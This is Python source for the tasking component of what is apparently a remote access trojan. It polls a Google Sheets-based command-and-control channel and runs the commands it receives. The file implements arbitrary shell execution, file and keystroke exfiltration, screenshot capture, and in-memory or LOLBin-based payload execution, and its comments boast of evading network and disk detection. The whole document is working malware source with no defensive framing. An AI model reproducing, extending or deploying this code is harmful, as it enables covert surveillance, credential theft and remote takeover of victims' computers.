"""
Agent tasking module - receives and executes commands from C2
"""
import os
import subprocess
from pathlib import Path
import sys
# Setup project imports
from common import import_helper

from common.config import AGENT_CREDENTIALS, DATA_TYPES
from common.utils import get_timestamp
from common.sheet_manager import AgentSheetManager
from agent.payload_loader import SheetBasedPayloadLoader

# Import optional modules (graceful failure if dependencies missing)
try:
    from agent.modules.screenshot import ScreenCapture
    SCREENSHOT_AVAILABLE = True
except ImportError:
    SCREENSHOT_AVAILABLE = False
    print("[!] Screenshot module unavailable (missing Pillow)")

try:
    from agent.modules.keylogger import Keylogger
    KEYLOGGER_AVAILABLE = True
except ImportError:
    KEYLOGGER_AVAILABLE = False
    print("[!] Keylogger module unavailable (missing pynput)")


class AgentTasking:
    """Handles command execution and task management"""

    def __init__(self, agent_sheet_id: str, exfiltrator):
        self.agent_sheet_id = agent_sheet_id
        self.sheet_manager = AgentSheetManager(AGENT_CREDENTIALS, agent_sheet_id)
        self.exfiltrator = exfiltrator
        self.payload_loader = SheetBasedPayloadLoader(agent_sheet_id)

        # Initialize optional modules
        self.screenshot_module = None
        self.keylogger = None

    def poll_tasks(self) -> list:
        """Poll for pending tasks from C2"""
        try:
            pending_tasks = self.sheet_manager.get_pending_tasks()
            return pending_tasks
        except Exception as e:
            print(f"[!] Error polling tasks: {e}")
            return []

    def execute_task(self, task: dict):
        """Execute a task and report result"""
        task_id = task.get('Task_ID')
        command = task.get('Command')
        args = task.get('Args', '')

        print(f"[*] Executing task: {task_id}")
        print(f"    Command: {command}")
        print(f"    Args: {args}")

        # Update status to running
        self.sheet_manager.update_task_status(
            task_id,
            'running',
            get_timestamp()
        )

        try:
            # Execute command
            result_session_id = None

            if command == 'download':
                # Exfiltrate file
                result_session_id = self.cmd_download(args)

            elif command == 'shell':
                # Execute shell command
                result_session_id = self.cmd_shell(args)

            elif command == 'sysinfo':
                # Gather system information
                result_session_id = self.cmd_sysinfo()

            elif command == 'ls' or command == 'dir':
                # List directory
                result_session_id = self.cmd_list_directory(args)

            elif command == 'pwd':
                # Print working directory
                result_session_id = self.cmd_pwd()

            elif command == 'execute_payload':
                # Download and execute payload from sheet
                result_session_id = self.cmd_execute_payload(args)

            elif command == 'execute_script':
                # Download and execute script from sheet (memory execution)
                result_session_id = self.cmd_execute_script(args)

            elif command == 'screenshot':
                # Capture screenshot and exfiltrate
                result_session_id = self.cmd_screenshot(args)

            elif command == 'keylog_start':
                # Start keylogger
                result_session_id = self.cmd_keylog_start(args)

            elif command == 'keylog_stop':
                # Stop keylogger
                result_session_id = self.cmd_keylog_stop()

            elif command == 'keylog_dump':
                # Dump captured keystrokes and exfiltrate
                result_session_id = self.cmd_keylog_dump()

            else:
                raise ValueError(f"Unknown command: {command}")

            # Update status to completed
            self.sheet_manager.update_task_status(
                task_id,
                'completed',
                get_timestamp(),
                result_session_id or 'success'
            )

            print(f"[+] Task completed: {task_id}")

        except Exception as e:
            print(f"[!] Task failed: {e}")
            self.sheet_manager.update_task_status(
                task_id,
                'failed',
                get_timestamp(),
                str(e)
            )

    def cmd_download(self, file_path: str) -> str:
        """Download (exfiltrate) a file"""
        if not os.path.exists(file_path):
            raise FileNotFoundError(f"File not found: {file_path}")

        session_id = self.exfiltrator.exfiltrate_file(file_path)
        return session_id

    def cmd_shell(self, command: str) -> str:
        """Execute shell command and exfiltrate output"""
        try:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=60
            )

            output = f"=== Command: {command} ===\n"
            output += f"Exit Code: {result.returncode}\n\n"
            output += "=== STDOUT ===\n"
            output += result.stdout
            output += "\n=== STDERR ===\n"
            output += result.stderr

            session_id = self.exfiltrator.exfiltrate_text(
                output,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return session_id

        except subprocess.TimeoutExpired:
            raise Exception("Command timeout (60s)")

    def cmd_sysinfo(self) -> str:
        """Gather and exfiltrate system information"""
        import platform
        import socket

        info = []
        info.append("=== SYSTEM INFORMATION ===\n")
        info.append(f"Hostname: {socket.gethostname()}")
        info.append(f"System: {platform.system()}")
        info.append(f"Release: {platform.release()}")
        info.append(f"Version: {platform.version()}")
        info.append(f"Machine: {platform.machine()}")
        info.append(f"Processor: {platform.processor()}")
        info.append(f"Python: {platform.python_version()}")

        try:
            import psutil
            info.append(f"\nCPU Count: {psutil.cpu_count()}")
            info.append(f"CPU Usage: {psutil.cpu_percent()}%")
            mem = psutil.virtual_memory()
            info.append(f"Memory Total: {mem.total / (1024**3):.2f} GB")
            info.append(f"Memory Available: {mem.available / (1024**3):.2f} GB")
            info.append(f"Memory Used: {mem.percent}%")
        except ImportError:
            info.append("\npsutil not available - limited system info")

        output = "\n".join(info)
        session_id = self.exfiltrator.exfiltrate_text(
            output,
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_list_directory(self, path: str = '.') -> str:
        """List directory contents"""
        if not path:
            path = '.'

        if not os.path.exists(path):
            raise FileNotFoundError(f"Path not found: {path}")

        output = [f"=== Directory Listing: {os.path.abspath(path)} ===\n"]

        try:
            entries = os.listdir(path)
            for entry in sorted(entries):
                full_path = os.path.join(path, entry)
                if os.path.isdir(full_path):
                    output.append(f"[DIR]  {entry}")
                else:
                    size = os.path.getsize(full_path)
                    output.append(f"[FILE] {entry} ({size} bytes)")
        except PermissionError:
            output.append(f"Permission denied: {path}")

        result = "\n".join(output)
        session_id = self.exfiltrator.exfiltrate_text(
            result,
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_pwd(self) -> str:
        """Get current working directory"""
        cwd = os.getcwd()
        session_id = self.exfiltrator.exfiltrate_text(
            f"Current Directory: {cwd}",
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_execute_payload(self, args: str) -> str:
        """
        Download payload from sheet and execute via LOLBin

        THIS MAINTAINS C2 ARCHITECTURE: All communication via Google Sheets API

        Args format: "session_id|lolbin_method"
        Example: "abc123|mshta"
        Example: "def456|auto" (auto-detect best method)

        Workflow:
        1. C2 uploads payload chunks to this agent's sheet
        2. Agent downloads chunks from sheet
        3. Agent reassembles payload
        4. Agent executes via LOLBin (Microsoft/Apple signed binary)
        """
        try:
            if '|' not in args:
                raise ValueError("Args format: session_id|lolbin_method")

            session_id, lolbin_method = args.split('|', 1)

            # Download and execute from sheet
            success = self.payload_loader.execute_payload_lolbin(session_id, lolbin_method)

            result = f"Sheet-based Payload Execution\n"
            result += f"Session ID: {session_id}\n"
            result += f"LOLBin Method: {lolbin_method}\n"
            result += f"Status: {'Success' if success else 'Failed'}\n"
            result += f"\n✓ All traffic via Google Sheets API (no direct IPs/domains)\n"

            result_session_id = self.exfiltrator.exfiltrate_text(
                result,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return result_session_id

        except Exception as e:
            raise Exception(f"Payload execution failed: {e}")

    def cmd_execute_script(self, args: str) -> str:
        """
        Download and execute script from sheet (memory execution)

        No files written to disk - executes in memory

        Args format: "session_id|script_type"
        Example: "abc123|python"
        Example: "def456|powershell"
        Example: "ghi789|bash"
        """
        try:
            if '|' not in args:
                raise ValueError("Args format: session_id|script_type")

            session_id, script_type = args.split('|', 1)

            # Download and execute script inline
            success = self.payload_loader.execute_script_from_sheet(session_id, script_type)

            result = f"Sheet-based Script Execution\n"
            result += f"Session ID: {session_id}\n"
            result += f"Script Type: {script_type}\n"
            result += f"Status: {'Success' if success else 'Failed'}\n"
            result += f"Execution: Memory-only (no disk writes)\n"
            result += f"\n✓ All traffic via Google Sheets API\n"

            result_session_id = self.exfiltrator.exfiltrate_text(
                result,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return result_session_id

        except Exception as e:
            raise Exception(f"Script execution failed: {e}")

    def cmd_screenshot(self, args: str) -> str:
        """
        Capture screenshot and exfiltrate
        Args format: [filename] (optional)
        """
        if not SCREENSHOT_AVAILABLE:
            raise ImportError("Screenshot module unavailable - install Pillow: pip install Pillow")

        try:
            # Initialize screenshot module if needed
            if not self.screenshot_module:
                self.screenshot_module = ScreenCapture()

            print("[*] Capturing screenshot...")

            # Capture screen
            img_bytes = self.screenshot_module.capture_screen()

            # Generate filename if not provided
            if not args:
                from datetime import datetime
                args = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"

            print(f"[+] Screenshot captured: {len(img_bytes)} bytes")

            # Exfiltrate screenshot
            result_session_id = self.exfiltrator.exfiltrate_bytes(
                img_bytes,
                filename=args,
                data_type=DATA_TYPES['FILE']
            )

            print(f"[+] Screenshot exfiltrated: {args}")
            return result_session_id

        except Exception as e:
            raise Exception(f"Screenshot capture failed: {e}")

    def cmd_keylog_start(self, args: str) -> str:
        """
        Start keylogger
        Args format: [duration_seconds] (optional, default: continuous)
        """
        if not KEYLOGGER_AVAILABLE:
            raise ImportError("Keylogger module unavailable - install pynput: pip install pynput")

        try:
            # Check if already running
            if self.keylogger and self.keylogger.running:
                return "Keylogger already running"

            # Initialize keylogger
            self.keylogger = Keylogger()

            # Start logging
            duration = int(args) if args and args.isdigit() else None
            self.keylogger.start()

            result = f"Keylogger started\n"
            if duration:
                result += f"Duration: {duration} seconds\n"
            else:
                result += "Duration: Continuous (stop with keylog_stop)\n"

            print(f"[+] {result.strip()}")

            # Exfiltrate status
            result_session_id = self.exfiltrator.exfiltrate_text(
                result,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return result_session_id

        except Exception as e:
            raise Exception(f"Keylogger start failed: {e}")

    def cmd_keylog_stop(self) -> str:
        """Stop keylogger"""
        if not KEYLOGGER_AVAILABLE:
            raise ImportError("Keylogger module unavailable")

        try:
            if not self.keylogger or not self.keylogger.running:
                return "Keylogger not running"

            # Stop keylogger
            self.keylogger.stop()

            result = f"Keylogger stopped\n"
            result += f"Keys captured: {len(self.keylogger.keys)}\n"
            result += "Use 'keylog_dump' to retrieve captured keys\n"

            print(f"[+] {result.strip()}")

            # Exfiltrate status
            result_session_id = self.exfiltrator.exfiltrate_text(
                result,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return result_session_id

        except Exception as e:
            raise Exception(f"Keylogger stop failed: {e}")

    def cmd_keylog_dump(self) -> str:
        """Dump captured keystrokes and exfiltrate"""
        if not KEYLOGGER_AVAILABLE:
            raise ImportError("Keylogger module unavailable")

        try:
            if not self.keylogger:
                raise Exception("Keylogger not initialized - start it first with keylog_start")

            # Get captured keys
            captured_keys = self.keylogger.get_log()

            if not captured_keys:
                result = "No keys captured"
            else:
                # Calculate duration
                from datetime import datetime
                if self.keylogger.start_time:
                    duration = (datetime.now() - self.keylogger.start_time).total_seconds()
                else:
                    duration = 0

                result = f"Keylogger Dump\n"
                result += f"=" * 60 + "\n"
                result += f"Keys captured: {len(self.keylogger.keys)}\n"
                result += f"Duration: {duration:.1f} seconds\n"
                result += f"\n{captured_keys}\n"

            print(f"[+] Dumping {len(self.keylogger.keys)} captured keys")

            # Exfiltrate captured keys
            result_session_id = self.exfiltrator.exfiltrate_text(
                result,
                data_type=DATA_TYPES['KEYLOG']
            )

            # Clear captured keys after dump
            self.keylogger.clear_log()

            return result_session_id

        except Exception as e:
            raise Exception(f"Keylog dump failed: {e}")
